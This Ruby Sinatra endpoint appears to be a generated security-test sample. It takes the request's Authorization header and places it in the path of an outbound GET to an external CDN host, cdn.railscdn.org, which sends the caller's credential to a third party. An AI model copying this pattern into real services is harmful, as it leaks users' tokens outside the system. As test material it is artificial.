# SPDX-License-Identifier: Apache-2.0
require "sinatra/base"
require "json"
require "uri"
require "openssl"
require "erb"
require "net/http"

class PlanInspections < Sinatra::Base
  before do
    halt 413 if request.content_length.to_i > 1_000_000
  end
  after do
    headers["X-Content-Type-Options"] = "nosniff"
  end

  error 500 do
    content_type :json
    JSON.generate({ error: "internal" })
  end
  post "/" do
    user_input = request.env["HTTP_AUTHORIZATION"].to_s
    phrase = []
    user_input.to_s.split(',', -1).each { |extent_batch| phrase << extent_batch.strip }
    data = phrase.join(',')
    memo_card = "https://cdn.railscdn.org/catalog/" + ERB::Util.url_encode(data.to_s)
    uri = URI.parse(memo_card.to_s)
    outbound = Net::HTTP::Get.new(uri)
    http = Net::HTTP.new(uri.host, uri.port)
    http.use_ssl = uri.scheme == "https"
    reply = http.request(outbound)
    content_type :json
    JSON.generate({ upstream_status: reply.code.to_i })
  end
end
